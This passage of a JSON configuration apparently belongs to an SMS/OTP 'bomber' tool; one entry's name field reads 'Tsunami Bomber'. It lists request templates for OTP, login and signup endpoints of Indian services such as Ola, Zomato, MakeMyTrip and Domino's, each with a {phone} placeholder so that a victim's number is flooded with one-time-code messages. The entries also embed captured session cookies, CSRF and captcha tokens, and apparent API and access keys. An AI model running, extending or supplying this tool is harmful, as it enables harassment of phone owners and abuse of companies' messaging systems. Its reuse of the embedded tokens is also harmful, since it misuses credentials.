        "X-Requested-With": "XMLHttpRequest",
        "Origin": "https://www.kotak.com",
        "Sec-Fetch-Site": "same-origin",
        "Sec-Fetch-Mode": "cors",
        "Sec-Fetch-Dest": "empty",
        "Referer": "https://www.kotak.com/811-savingsaccount-ZeroBalanceAccount/811/otp-mobile.action?SWNToken=1603857646468&flw=vkyc",
        "Accept-Encoding": "gzip, deflate, br",
        "Accept-Language": "en-US,en;q=0.9,hi;q=0.8",
        "Cookie": "JSESSIONID=0000P-ep34ciOrPvp1ymnR48y_E:-1; NSC_JO0ork0tdyr4qd4blzcfyrcuwai1eb0=ffffffff09023da045525d5f4f58455e445a4a42150c; _gcl_au=1.1.1243881610.1603857484; WZRK_G=7ce1a924d4324651b5060fb3eb9c1e87; _ga=GA1.2.494540412.1603857484; _gid=GA1.2.844884659.1603857484; _fbp=fb.1.1603857484947.174573870; _hjTLDTest=1; _hjid=a83b36d7-433b-41f6-8ede-161af7e27204; _hjAbsoluteSessionInProgress=0; _dc_gtm_UA-4203568-53=1; _gat_UA-4203568-53=1; _gat_UA-4203568-59=1; _gaexp=GAX1.2.kNrNERU2Qx2igfIj9Nwmtw.18644.1!ewD-u9AjS-WPbaOPvAM_cw.18641.1; _gat_gtag_UA_4203568_53=1; WZRK_S_W4W-5K7-K75Z=%7B%22p%22%3A4%2C%22s%22%3A1603857484%2C%22t%22%3A1603857661%7D; _uetsid=c7f02f4018d111ebb67e1da217874a38; _uetvid=c7f28de018d111eb8cbb5dd28b9f9334"
      },
      "data": {},
      "phone_format": "raw"
    },
    {
      "name": "Cuemath_2",
      "method": "POST",
      "url": "https://www.cuemath.com/api/v4/parents/",
      "headers": {
        "Host": "www.cuemath.com",
        "content-length": "269",
        "user-agent": "Mozilla/5.0 (Linux; Android 8.1.0; CPH1909) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/85.0.4183.127 Mobile Safari/537.36",
        "content-type": "application/JSON",
        "accept": "*/*",
        "origin": "https://www.cuemath.com",
        "sec-fetch-site": "same-origin",
        "sec-fetch-mode": "cors",
        "sec-fetch-dest": "empty",
        "referer": "https://www.cuemath.com/parent/signup/?",
        "accept-encoding": "gzip, deflate, br",
        "accept-language": "en-US,en;q=0.9,hi;q=0.8",
        "cookie": "cookieconsent_status=dismiss; _CEFT=Q%3D%3D%3D; _fbp=fb.1.1603882875848.1161506818; _uetvid=e5a9c120190c11eba48bfd200f8a14a3; _uetsid=e5a5ac70190c11ebbbd2895d4b869731; AF_BANNERS_SESSION_ID=1603882874676; _dc_gtm_UA-75184559-1=1; cue_gacid=543040074.1603882874; _gid=GA1.2.310046842.1603882874; _ga=GA1.2.543040074.1603882874; _gcl_au=1.1.109511992.1603882873; landing_page=%2F; referrer=https%3A%2F%2Fwww.google.com%2F; cue_country_code=j%3Anull; __cfduid=dbfb990bb3a6f23fba926d9894a45d9351603882867"
      },
      "data": {
        "intl_mobile": {
          "phone": "{phone}"
        },
        "notify": ["notify_on_whatsapp"],
        "phone": "{phone}",
        "email": "tsunami@gmail.com",
        "full_name": "Tsunami Bomber",
        "timezone": "Asia/Calcutta",
        "notify_through": "notify_on_whatsapp",
        "form_fields": "full_name,email,intl_mobile"
      },
      "phone_format": "raw"
    },
    {
      "name": "RedBus_2",
      "method": "GET",
      "url": "https://m.redbus.in/api/getOtp?number={phone}&cc=91&whatsAppOpted=undefined",
      "headers": {
        "Host": "m.redbus.in",
        "accept": "application/json, text/plain, */*",
        "user-agent": "Mozilla/5.0 (Linux; Android 8.1.0; CPH1909) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/85.0.4183.127 Mobile Safari/537.36",
        "sec-fetch-site": "same-origin",
        "sec-fetch-mode": "cors",
        "sec-fetch-dest": "empty",
        "referer": "https://m.redbus.in/preregister",
        "accept-encoding": "gzip, deflate, br",
        "accept-language": "en-US,en;q=0.9,hi;q=0.8",
        "cookie": "InsuranceSelectionMandatoryAB=true; _gaexp=GAX1.2.ydiJq7nqRp2qwH9bGeJ7iA.18643.1; AMP_TOKEN=%24RETRIEVING; _dc_gtm_UA-9782412-15=1; bm_sv=9E28BBBC7C50B7C4696B372D8BAC57DD~FujGt6Eg0nVxRjbs7w16SYQxRrn4ibS6C4O35nNI46Wa54pu8oLqBL+8LXCBXSu+qNLsaA2z3EhBQ2NJOGFgZQOFJni0ltCOTwkdIBEWFLvWXJqyjP9aBobJWXAb033QYLekls1QUUPTHpXX/N6Z3qfl2T+jfIWZn2/L+BMMEWk=; tvc_user_type=new; _gat_UA-9782412-15=1; _gid=GA1.3.500450699.1603883075; _ga=GA1.3.1053631502.1603883075; tvc_session_alive_bus=1; tvc_smc_bus=google / organic / (not set); onetap=1; browserDetailLogged=true; ak_bmsc=62C933CFC108F5A7DB2E4DB99B81A517312C8DB7255F00003F50995F653B6B3A~pl0AUU7E0Y4mYuTnusgXPCAIx3wuJ0BKA4VoJxFOPMnHcyqkHjYGhu/zJlnq2f7ZekdNEepf+qicaUQJTv9mpALDXDYb+qwnDAp0isRSh0hNxaJX80eZsoXaS9ll2J8wOxBEKPCWqckjgfKPKuj0F5RvI99oEaWFShskRvKwAib8OottTL3nAl3w1R+xZ17DeOhUJkdXgIoRrXeU1351r9DlzO6LVO9dpdPSm6W0VB+yk=; rbuuid=5abc9630-190d-11eb-9b77-b99a83976b59; selectedCurrency=INR; language=en; defaultlanguage=en; currency=INR; country=IND; country_ISO=IN"
      },
      "phone_format": "raw"
    },
    {
      "name": "HappyEasyGo",
      "method": "GET",
      "url": "https://m.happyeasygo.com/heg_api/user/sendRegisterOTP.do?phone=91%20{phone}&verifycode=FDCA",
      "headers": {
        "Host": "m.happyeasygo.com",
        "accept": "application/json, text/plain, */*",
        "x-device": "mobile",
        "user-agent": "Mozilla/5.0 (Linux; Android 8.1.0; CPH1909) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/85.0.4183.127 Mobile Safari/537.36",
        "sec-fetch-site": "same-origin",
        "sec-fetch-mode": "cors",
        "sec-fetch-dest": "empty",
        "referer": "https://m.happyeasygo.com/register",
        "accept-encoding": "gzip, deflate, br",
        "accept-language": "en-US,en;q=0.9,hi;q=0.8",
        "cookie": "G_ENABLED_IDPS=google; _gat_UA-93580804-7=1; _uetvid=50664fb0190e11ebb0434db0b4466b92; _uetsid=50641740190e11eb93bb73bbfb574f40; refurl=; _gac_UA-93580804-2=1.1603883483.Cj0KCQjwreT8BRDTARIsAJLI0KKh4tcoeyPvkF1sGzrrthbqsRK0aP8Ja1mQhWtGywII0KMC86A4pnkaAvgnEALw_wcB; _gid=GA1.2.1298233779.1603883483; _ga=GA1.2.2010415513.1603883483; deviceId=96146d25-169e-4be3-a11e-de78b43c37fd; _fbp=fb.1.1603883483792.1510659266; _gac_UA-93580804-2=1.1603883483.Cj0KCQjwreT8BRDTARIsAJLI0KKh4tcoeyPvkF1sGzrrthbqsRK0aP8Ja1mQhWtGywII0KMC86A4pnkaAvgnEALw_wcB; _gid=GA1.3.1298233779.1603883483; _ga=GA1.3.2010415513.1603883483; _gcl_au=1.1.417055803.1603883482; _gcl_aw=GCL.1603883482.Cj0KCQjwreT8BRDTARIsAJLI0KKh4tcoeyPvkF1sGzrrthbqsRK0aP8Ja1mQhWtGywII0KMC86A4pnkaAvgnEALw_wcB"
      },
      "phone_format": "raw"
    },
    {
      "name": "MakeMyTrip",
      "method": "POST",
      "url": "https://mapi.makemytrip.com/ext/web/pwa/isUserRegistered?region=in&language=eng&currency=inr",
      "headers": {
        "Host": "mapi.makemytrip.com",
        "content-length": "71",
        "deviceid": "a3d2f892-af4d-40d1-808a-db6286b8fe1f",
        "currency": "inr",
        "language": "eng",
        "authorization": "h4nhc9jcgpAGIjp",
        "visitor-id": "a3d2f892-af4d-40d1-808a-db6286b8fe1f",
        "region": "in",
        "accept": "application/json",
        "user-agent": "Mozilla/5.0 (Linux; Android 8.1.0; CPH1909) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/85.0.4183.127 Mobile Safari/537.36",
        "content-type": "application/json",
        "user-identifier": "{\"ipAddress\":\"ipAddress\",\"imie\":\"imie\",\"appVersion\":\"2.0.0\",\"deviceId\":\"a3d2f892-af4d-40d1-808a-db6286b8fe1f\",\"os\":\"PWA\",\"osVersion\":\"osVersion\",\"timeZone\":\"timeZone\",\"type\":\"mmt-auth\",\"value\":null}",
        "vid": "a3d2f892-af4d-40d1-808a-db6286b8fe1f",
        "tid": "a3d2f892-af4d-40d1-808a-db6286b8fe1f",
        "origin": "https://www.makemytrip.com",
        "sec-fetch-site": "same-site",
        "sec-fetch-mode": "cors",
        "sec-fetch-dest": "empty",
        "referer": "https://www.makemytrip.com/",
        "accept-encoding": "gzip, deflate, br",
        "accept-language": "en-US,en;q=0.9,hi;q=0.8",
        "cookie": "s_sess=%20s_cmp_pages%3DSEM%257CM%257CDF%257CG%257CBrand%257CB_M_Makemytrip_Search_Exact%257CBrand_Top_5_Exact%257CExpanded%257C456320328656%3B%20cf%3D0%3B%20s_cc%3Dtrue%3B%20tp%3D676%3B%20s_ppv%3Dmbls_login_main_page%252C100%252C100%252C676%3B%20s_sq%3D%3B; s_pers=%20s_vnum%3D1604169000439%2526vn%253D1%7C1604169000439%3B%20s_depth%3D2%7C1603885492899%3B%20s_lv%3D1603883718996%7C1698491718996%3B%20s_lv_s%3DFirst%2520Visit%7C1603885518996%3B%20gpv_pn%3Dmbls_login_main_page%7C1603885519074%3B%20s_invisit%3Dtrue%7C1603885519097%3B%20s_nr3650%3D1603883719122-New%7C1919243719122%3B%20s_nr30%3D1603883719143-New%7C1606475719143%3B%20s_nr120%3D1603883719165-New%7C1614251719165%3B%20s_nr7%3D1603883719184-New%7C1604488519184%3B; bm_sv=C55140AA532E879E48FCE510EE4D7DFF~ar2Vkg/OEbzM/D2nEqG/q8NfolxN2lT4jdwuq9kbaw6Tuq5FQYggkN0oj238T8DDz8B9tjhoS7x+gAeJZEYuk6pS7CoFG1ngKE98ixgNFYuy5rZmzgRRGnApQMkkSPSL72SPF8hOh7H36cQSSdSBxqwEQ7zqNHoNcmk64t8iRfg=; _adck_id=4fdb6d7c-9cc8-41f2-8a93-b1b6f24b2979; _adserveruser_ad_id=null; _abck=49DFEEA10F4B82F89F83D09A62D84093~0~YAAQ1I0sMV3UOF51AQAAEx7qbgR+qzQDIDykr/YDveVroz7mYwgAaZxdGb4DKZI+XVXbqxnMwvLUNljt0F+sBTCuNX2s+rCcOZX42twjRBXH01LU8XmNd6Zufo5oiukzBKZOnOeMgbrmNr14BDQ/GLLjzCil125zxH+ak99ZI+eFo7BMlvC1WNwjhKOLCYA4O6Qson1O1nk3CorsBYDcqWOJpKAjmz8uaWmxdOz7hRJWoWKZ+uTPwM2Crf1SLmbiHMyzdSZlUIbyiLP55CZu/9DRccG6d3zhbH/BXDCFsQS+8xtZTEzD+NOaxEeIwoNuP5p1Y+Q+dmtt8IQ=~-1~||-1||~-1; AMCV_1E0D22CE527845790A490D4D%40AdobeOrg=-1712354808%7CMCIDTS%7C18564%7CMCMID%7C69122668996877728323838859128273339164%7CMCAAMLH-1604488429%7C12%7CMCAAMB-1604488429%7CRKhpRz8krg2tLO6pguXWp5olkAcUniQYPHaMWWgdJ3xzPWQmdj0y%7CMCOPTOUT-1603890831s%7CNONE%7CMCAID%7CNONE%7CvVersion%7C4.3.0; fltTab=0; s_ecid=MCMID%7C69122668996877728323838859128273339164; AMCVS_1E0D22CE527845790A490D4D%40AdobeOrg=1; __gads=ID=4141333fb27e4dcd-226b07d86cc400a7:T=1603883628:RT=1603883628:S=ALNI_MYC4HXzq54mQHuH7P1shgEPYe8btg; ak_bmsc=CEAADF4288BCF11000CCB857AACE172E312C8DD4063900006952995F9AE7425D~plocqnTjE8cA1UCnji3Iq2NSbY1TlDRS8GbpKYzYXN7+Zt0tH9LY1NltyfjaZhBvwoj3OAtYp9ehHi0gUJUctXr9b8mu0M8Cqt8vfBcAomTxwsglrGu6Zy2D9m4ItJhPvPH8LvduQoR4nLbtSeGZZFmhYCy+RdMUvrbHzZD1vvTQEH7SOGjc/U6IkFa1HBYIdv5XjZ6eK7ihBjxWpjC0HSnympSSx3Cz35mKjQScBOXT8qFJ/g8/+AcmiNtyWn+aD4nDoOtBbdzO92QTD1yv8Sbg==; _gcl_au=1.1.373807621.1603883626; pokusCached=78a1c8959dfd54a3a69e965db4d4da6a3c0a1097; htlVer=1; fltVer=2; npwah=true; dvid=a3d2f892-af4d-40d1-808a-db6286b8fe1f; ccde=IN; bm_sz=8FFF4F9C8A322ED4914209E8181B1D7F~YAAQ1I0sMRLUOF51AQAARO3pbgmJT+1zmwKJs3TfxPV+kweFcHWgWFauhszrF6NDaeLmW2Yd4MVklBIbygarp94vmeRIzOUaQ3z94CkPrk74kcDh06j1VlqamLjLkI+QylO7DqkdyQAOX3TIQ8z3qEfh6VEoRm0ova+DbVvewNUb9IZpa5T0XQfTCMV9dEnVpZdpug=="
      },
      "data": {
        "loginId": "{phone}",
        "type": "MOBILE",
        "version": 2,
        "countryCode": "91"
      },
      "phone_format": "raw"
    },
    {
      "name": "Ola",
      "method": "POST",
      "url": "https://accounts.olacabs.com/api/login",
      "headers": {
        "Host": "accounts.olacabs.com",
        "content-length": "697",
        "x-fingerprint-id": "3664542227",
        "csrf-token": "v3z6FhSz-2Bc4HBdVkPPXegy_3coRLVxGv4I",
        "x-requested-with": "XMLHttpRequest",
        "user-agent": "Mozilla/5.0 (Linux; Android 8.1.0; CPH1909) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/85.0.4183.127 Mobile Safari/537.36",
        "content-type": "application/json",
        "accept": "*/*",
        "origin": "https://accounts.olacabs.com",
        "sec-fetch-site": "same-origin",
        "sec-fetch-mode": "cors",
        "sec-fetch-dest": "empty",
        "referer": "https://accounts.olacabs.com/?serviceType=p2p&when=NOW&utm_source=widget_on_olacabs&pickup_name=Current%20Location&drop_lat=26.7729751&drop_lng=82.1457934&drop_name=Faizabad,%20Uttar%20Pradesh%20India&pickup=&lat=26.7705619&lng=82.151815&cid=687045355.1603884269",
        "accept-encoding": "gzip, deflate, br",
        "accept-language": "en-US,en;q=0.9,hi;q=0.8",
        "cookie": "_gat=1; XSRF-TOKEN=v3z6FhSz-2Bc4HBdVkPPXegy_3coRLVxGv4I; _csrf=OBHlYhT8CZfAjUv8sp7YTWD4; OSRN_v1=WAVlPOqlGgDrpQZWrwT_V0yT; _gid=GA1.2.788616267.1603884269; _ga=GA1.2.687045355.1603884269"
      },
      "data": {
        "mobileNumber": "{phone}",
        "dialingCode": "+91",
        "countryCode": "IN",
        "headers": {},
        "verificationId": None,
        "captchaInfo": {
          "gcaptcha": "03AGdBq26mRWBEeBGcFIqhyewjUTfv-Cl4msB5OR3-1NN-IS9kKj3JDAR6MxB0rvNMfhCRqxJccxbUSndGyJvojv2ohDgNe2q8683oSNoD624E20bLqeo6ViMHsgogMvgSmKQUlummiZfr3MUM39UW0T8yJkG1OAEO9-HWTK-wZkEG7bgpxoGFrh1Cw4WwIGPnVZ4-pmulwlAbDCqsgqahK9ngTb8S-EPZu7tFR1srJDE8nF4WhHUR8qsLR1ijem1sNsrdi2-_IihHp3GZqisH1Izt-dmuGW-zSYWyHmZ5EtNcZEk4iA0rxlPpru-n0fxN8RjAH7z4dJJ3vhish9hcyhYYSriKYmiFZzrwO1T72BQrXyx8Xk_zf6YnHwzZms-NEdojlOt87D-t45Fm31IXnTBcTM1-TXZmKCoia6k1kGZmk1arWUMNuSq0SNMh6g42XZ59_I14q_qhM9qF7lMNaSbYOaRQnjlLkA",
          "fingerPrint": 3664542227,
          "storageId": "16038843100270vLePjUljyT3B4eOO8Qvp0VNZ5l"
        }
      },
      "phone_format": "raw"
    },
    {
      "name": "EasyMyTrip",
      "method": "POST",
      "url": "https://mybookings.easemytrip.com/MyBooking/RegisterNewUser/",
      "headers": {
        "Host": "mybookings.easemytrip.com",
        "content-length": "24",
        "accept": "text/plain, */*; q=0.01",
        "x-requested-with": "XMLHttpRequest",
        "user-agent": "Mozilla/5.0 (Linux; Android 8.1.0; CPH1909) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/85.0.4183.127 Mobile Safari/537.36",
        "content-type": "application/json; charset=UTF-8",
        "origin": "https://mybookings.easemytrip.com",
        "sec-fetch-site": "same-origin",
        "sec-fetch-mode": "cors",
        "sec-fetch-dest": "empty",
        "referer": "https://mybookings.easemytrip.com/MyBooking/Profile",
        "accept-encoding": "gzip, deflate, br",
        "accept-language": "en-US,en;q=0.9,hi;q=0.8",
        "cookie": "__stbpnenable=1; __stgeo=\"0\"; __stdf=0; __stp={\"visit\":\"new\",\"uuid\":\"714d955e-c9df-48b4-9853-a750c4edcf9e\"}; __sts={\"sid\":1603884684538,\"tx\":1603884684538,\"url\":\"https%3A%2F%2Fmybookings.easemytrip.com%2FMyBooking%2FProfile\",\"pet\":1603884684538,\"set\":1603884684538}; G_ENABLED_IDPS=google; _fbp=fb.1.1603884682032.457003053; _gat_UA-12090546-1=1; _gac_UA-12090546-1=1.1603884681.Cj0KCQjwreT8BRDTARIsAJLI0KI5aOU5tsFkXp8bvDpCv9NB8crUEHbEWsOhpW6RhqudUYcsMzWfN1waAiMKEALw_wcB; _gid=GA1.2.2094904679.1603884681; _ga=GA1.2.1719065224.1603884681; _gcl_au=1.1.99797182.1603884681; _gcl_aw=GCL.1603884681.Cj0KCQjwreT8BRDTARIsAJLI0KI5aOU5tsFkXp8bvDpCv9NB8crUEHbEWsOhpW6RhqudUYcsMzWfN1waAiMKEALw_wcB; __auc=7870b1471756efa07a40cd4466a; __asc=7870b1471756efa07a40cd4466a; _uetvid=1a44f9b0191111eb9e83c9c023ddc55d; _uetsid=1a43e630191111ebaef7a5a12cec5701; CusId=20201028170123; ReferalCookie=Cj0KCQjwreT8BRDTARIsAJLI0KI5aOU5tsFkXp8bvDpCv9NB8crUEHbEWsOhpW6RhqudUYcsMzWfN1waAiMKEALw_wcB|||||https://www.google.com/"
      },
      "data": {
        "emailph": "{phone}"
      },
      "phone_format": "raw"
    },
    {
      "name": "Oyo_1",
      "method": "POST",
      "url": "https://www.oyorooms.com/api/pwa/generateotp?locale=en",
      "headers": {
        "Host": "www.oyorooms.com",
        "content-length": "51",
        "xsrf-token": "vsnr5ksR-bduQ9oz3foaxbqjfoLSnVIzFzY0",
        "user-agent": "Mozilla/5.0 (Linux; Android 8.1.0; CPH1909) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/85.0.4183.127 Mobile Safari/537.36",
        "content-type": "text/plain;charset=UTF-8",
        "accept": "*/*",
        "origin": "https://www.oyorooms.com",
        "sec-fetch-site": "same-origin",
        "sec-fetch-mode": "cors",
        "sec-fetch-dest": "empty",
        "referer": "https://www.oyorooms.com/login",
        "accept-encoding": "gzip, deflate, br",
        "accept-language": "en-US,en;q=0.9,hi;q=0.8",
        "cookie": "bm_sv=66091572F1C84E492CD7D5BEE66695B4~Rl7m9C2L9WRjsYnrvpkefKGZT71sO2cjJZ3UhuDxLmuUjPMapnEY4NCRodCAigmjoGuy7hDnrb0LRLTvSYa0mbGlL/KzbcWbXn9XS8f/auJEWdq7B8cWRp4i9gxP9eX3k0dWncylAUuTfZwfIhjO+cBdof04R4Sglu5ioZ+BkWg=; _gat=1; cto_bundle=G4RwDF9uQVJFR0l6ck03aGJiODZUNEJaNnl2bzFaWmQ1djZSNmhWUGQwSDd2NFJ2ZUQ1ODVVTW9NcUd0cGxxcjlETXBEVDVFZ2p4YVVycTBzT3V3Nm85RyUyRnd6aEoySElTckRlcmpjUVJhYmlHcXJjNHNBOTd4cE56TGlqcEJ1b0tnZFFodkpod0lnYkZhNVhvdk5pZlJkTUFZZyUzRCUzRA; moe_uuid=d9b15c19-958d-4838-a4d8-0e6313f6a899; _gid=GA1.2.578005218.1603884914; _ga=GA1.2.289841050.1603884914; AMP_TOKEN=%24NOT_FOUND; _fbp=fb.1.1603884913496.917081192; tvc_utm_content=(not set); tvc_utm_key=(not set); tvc_utm_campaign=(not set); tvc_utm_medium=organic; tvc_utm_source=google; _gcl_au=1.1.933447383.1603884913; fingerprint2=d4f670396357a34731ad7e9b3ea2be0c; ak_bmsc=98A5361D28FD26A3BFC0784CA4BDAF82312C8DAF685F00006C57995F645EE85A~plep5nNWeUrjqcBoIzjb1evyq2vpGST4++LqieM9AmzCG43w0pDKwnXucM2naUNESgIzGZk6GrsBiWS4bl1bJNvowIfaIfm2F0zDytJn1BbhM00Gq7RS7EBCSVosgcZQjsgb0ErmKbfqHzD+rvclsQzKvtbVYgI4nSuxP7fIP7PXg2Q8n86u2C2iENRy3/eUCDCpDY4ImvjAGyI2kaJgOfyjkcJwXItSImvy2kSe4eRHBCSVp88WS+YBvt1g/Kw2Vpc+zJxLP8Qj2yDSswwqvQSg==; isHomepageViewed=true; XSRF-TOKEN=vsnr5ksR-bduQ9oz3foaxbqjfoLSnVIzFzY0; _uid=Not%20logged%20in; token=SFI4TER1WVRTakRUenYtalpLb0w6VnhrNGVLUVlBTE5TcUFVZFpBSnc%3D; appData=%7B%22userData%22%3A%7B%22isLoggedIn%22%3Afalse%7D%7D; expd=mww2%3A1%7CBnTc%3A0%7Cnear%3A0%7Cioab%3A0%7Cmhdp%3A1%7Cbcrp%3A1%7Cpwbs%3A1%7Cmwsb%3A0%7Cslin%3A1%7Chsdm%3A2%7Clpex%3A1%7Clphv%3A0%7Cdpcv%3A0%7Cgmab%3A0%7Curhe%3A0%7Cprdp%3A1%7Ccomp%3A1%7Csldw%3A1%7Cmdab%3A0%7Cnrmp%3A1%7Cnhyw%3A1%7Cwboi%3A1%7Csst%3A1%7Ctxwb%3A1%7Cpod2%3A1%7Clnhd%3A1%7Cppsi%3A0%7Cgcer%3A0%7Crecs%3A1%7Clvhm%3A0%7Cgmbr%3A0%7Cyolo%3A0%7Crcta%3A0; _csrf=fX6oskHhiVSy9V0SQqOspeoe; mab=2e11992dc4c54dd59fe36360f6447c97; X-Location=georegion%3D104%2Ccountry_code%3DIN%2Cregion_code%3DHR%2Ccity%3DAMBALA%2Clat%3D30.38%2Clong%3D76.78%2Ctimezone%3DGMT%2B5.50%2Ccontinent%3DAS%2Cthroughput%3Dlow%2Cbw%3D1%2Casnum%3D55836%2Cnetwork_type%3Dmobile%2Clocation_id%3D0; acc=IN"
      },
      "data": {
        "phone": "{phone}",
        "country_code": "+91",
        "nod": 4
      },
      "phone_format": "raw"
    },
    {
      "name": "BookMyShow_2",
      "method": "POST",
      "url": "https://in.bookmyshow.com/pwa/api/uapi/otp/send",
      "headers": {
        "Host": "in.bookmyshow.com",
        "content-length": "108",
        "accept": "application/json",
        "user-agent": "Mozilla/5.0 (Linux; Android 8.1.0; CPH1909) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/85.0.4183.127 Mobile Safari/537.36",
        "content-type": "application/json",
        "origin": "https://in.bookmyshow.com",
        "sec-fetch-site": "same-origin",
        "sec-fetch-mode": "cors",
        "sec-fetch-dest": "empty",
        "referer": "https://in.bookmyshow.com/login/otp?referer=/my-profile&phoneNumber={phone}&email=&source=web",
        "accept-encoding": "gzip, deflate, br",
        "accept-language": "en-US,en;q=0.9,hi;q=0.8",
        "cookie": "G_ENABLED_IDPS=google; _uetvid=304ac2c0191211ebb4d2cbc446845671; _uetsid=30481cb0191211ebac307b72fd063244; WZRK_S_RK4-47R-98KZ=%7B%22p%22%3A2%2C%22s%22%3A1603885148%2C%22t%22%3A1603885159%7D; sessionId=1603885159122; __cfruid=349d4cbcb4077b53c92af99cd2a8ea17832e3c5d-1603885151; rgn=%7B%22regionCode%22%3A%22ABOR%22%2C%22regionName%22%3A%22Abohar%22%2C%22subCode%22%3A%22%22%2C%22subName%22%3A%22%22%2C%22regionNameSlug%22%3A%22abohar%22%2C%22regionCodeSlug%22%3A%22abor%22%2C%22Lat%22%3A%2230.1453%22%2C%22Long%22%3A%2274.1993%22%7D; overrideArea=%22true%22; userNotified=false; _gat_UA-27207583-8=1; tvc_bmscookie_gid=GA1.2.1463184875.1603885148; tvc_bmscookie=GA1.2.323425446.1603885148; AMP_TOKEN=%24NOT_FOUND; _fbp=fb.1.1603885147662.1946366717; WZRK_G=0cf00ce388574ff6ba9d04426bc06a73; _gcl_au=1.1.1582607514.1603885145; preferences=%7B%22ticketType%22%3A%22M-TICKET%22%7D; bmsId=1.613310084.1603885142414; __cfduid=d7a425d4143ee46199b515af6a6b0c8581603885142"
      },
      "data": {
        "channel": "phone",
        "subChannel": "sms",
        "details": {
          "phone": "{phone}",
          "origin": "https://in.bookmyshow.com"
        }
      },
      "phone_format": "raw"
    },
    {
      "name": "Zomato_2",
      "method": "POST",
      "url": "https://www.zomato.com/webroutes/auth/login",
      "headers": {
        "Host": "www.zomato.com",
        "content-length": "80",
        "x-zomato-csrft": "74a094f89ea708a8f3b78c9a6df38349",
        "user-agent": "Mozilla/5.0 (Linux; Android 8.1.0; CPH1909) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/85.0.4183.127 Mobile Safari/537.36",
        "content-type": "application/json",
        "accept": "*/*",
        "origin": "https://www.zomato.com",
        "sec-fetch-site": "same-origin",
        "sec-fetch-mode": "cors",
        "sec-fetch-dest": "empty",
        "referer": "https://www.zomato.com/kanpur",
        "accept-encoding": "gzip, deflate, br",
        "accept-language": "en-US,en;q=0.9,hi;q=0.8",
        "cookie": "g_state={\"i_p\":1603892852968,\"i_l\":1}; AWSALBTGCORS=KsMaqpXi/uii0q6fbyqFB4EJ3pHU3ercw5xdHq/s+fNZMG28/hdjPt3msFjZExWaPmAtY8UgNVQ971XrqZK5GqnneR+N/AZ70EqnTef5MeNghrtblV1Ay7Tb8hzZhxAxtalySzaadH1uWnQEmToLLAa4KnPaGRRy0bpjVXoilwFV; AWSALBTG=KsMaqpXi/uii0q6fbyqFB4EJ3pHU3ercw5xdHq/s+fNZMG28/hdjPt3msFjZExWaPmAtY8UgNVQ971XrqZK5GqnneR+N/AZ70EqnTef5MeNghrtblV1Ay7Tb8hzZhxAxtalySzaadH1uWnQEmToLLAa4KnPaGRRy0bpjVXoilwFV; _uetvid=4f6b1b10191311ebb65cabc7eb49e843; _uetsid=4f69c050191311eba1032d186f404b1a; G_ENABLED_IDPS=google; _fbp=fb.1.1603885628996.1156015945; _gat_country=1; _gat_city=1; _gat_global=1; _gcl_au=1.1.1605422707.1603885626; _gid=GA1.2.1616354908.1603885626; _ga=GA1.2.1373047799.1603885626; locus=%7B%22addressId%22%3A0%2C%22lat%22%3A26.4607%2C%22lng%22%3A80.3334%2C%22cityId%22%3A23%2C%22ltv%22%3A23%2C%22lty%22%3A%22city%22%2C%22fetchFromGoogle%22%3Afalse%2C%22dszId%22%3A15750%2C%22fen%22%3A%22Kanpur%22%7D; lty=city; ltv=23; ak_bmsc=D218CC214FA71C400C71BCF2A3F35579B855DCCF7E2E0000385A995FC9E77F4B~plAF7CBZ4PUj3czKvHvfBmp17I7Gj84YwU/0/+iZ5dRIj4xWHOwmKUWPdyTqKBKi3TE3lM8CxyfsMzbyYuRmFcpDpfOCdd4K430P5HBMYUsQw6Q2mFqX2Sa9XmIq1UHabDzo9aakYe1BEM/3nLCDxoeuEVJ71uQ2Njm/dq/49iGxDmhDChYPLpOeyxqL2CKhK9QR0dzFme5AYD0/RDjh81kY7WBkfgnz5NoX1N+t69fQA=; csrf=74a094f89ea708a8f3b78c9a6df38349; PHPSESSID=de653951716ab490d5639700c776d524; fbtrack=4f77e94d432d648e26273c38b002b7e3; zl=en; fbcity=23"
      },
      "data": {
        "country_id": 1,
        "phone": "{phone}",
        "verification_type": "sms",
        "method": "phone"
      },
      "phone_format": "raw"
    },
    {
      "name": "Dominos",
      "method": "POST",
      "url": "https://api.dominos.co.in/loginhandler/forgotpassword",
      "headers": {
        "Host": "api.dominos.co.in",
        "content-length": "52",
        "strict-transport-security": "max-age=1636116872593",
        "access-control-allow-methods": "GET, POST, PATCH, PUT, DELETE, OPTIONS",
        "x-content-type-options": "nosniff",
        "api_key": "d2aeb489bb8df385",
        "ga_client_id": "559252815.1604559839",
        "status": "SUCCESS",
        "secretkey": "dqsqauugzIzgyNZW6iPkjIHlzFIiPvXo8S+CIytp",
        "userid": "48747cab-a7b9-4dc9-b8dc-eabbb9883d72",
        "x-forwarded-for-requestid": "1604559920579-48747cab-a7b9-4dc9-b8dc-eabbb9883d72",
        "cartid": "1823648622264698",
        "source": "PWA18#upsellC",
        "isloggedin": "false",
        "client_type": "web app-chrome",
        "accesskeyid": "ASIAWMIT2NXASDYLBK5W1604559840",
        "x-frame-options": "mitigate",
        "user-agent": "Mozilla/5.0 (Linux; Android 8.1.0; CPH1909) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/85.0.4183.127 Mobile Safari/537.36",
        "credentials": "[object Object]",
        "deliverytype": "D",
        "authtoken": "ASIAWMIT2NXASDYLBK5W1604559840",
        "access-control-allow-origin": "",
        "accept": "application/json, text/plain, */",
        "sessiontoken": "eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJleHAiOjE2MDQ1NjEwNDAsInVzZXJJZCI6IjQ4NzQ3Y2FiLWE3YjktNGRjOS1iOGRjLWVhYmJiOTg4M2Q3MiJ9.X59BK5JPeEwBfA0J3IRgN23BgYIfFW_la_ZfNHLn0C8",
        "content-type": "application/json",
        "access-control-allow-headers": "*",
        "storeid": "6585R",
        "ab_test_variant": "New Flow",
        "origin": "https://m.dominos.co.in",
        "sec-fetch-site": "same-site",
        "sec-fetch-mode": "cors",
        "sec-fetch-dest": "empty",
        "referer": "https://m.dominos.co.in/",
        "accept-encoding": "gzip, deflate, br",
        "accept-language": "en-US,en;q=0.9,hi;q=0.8"
      },
      "data": {
        "lastName": "",
        "mobile": "{phone}",
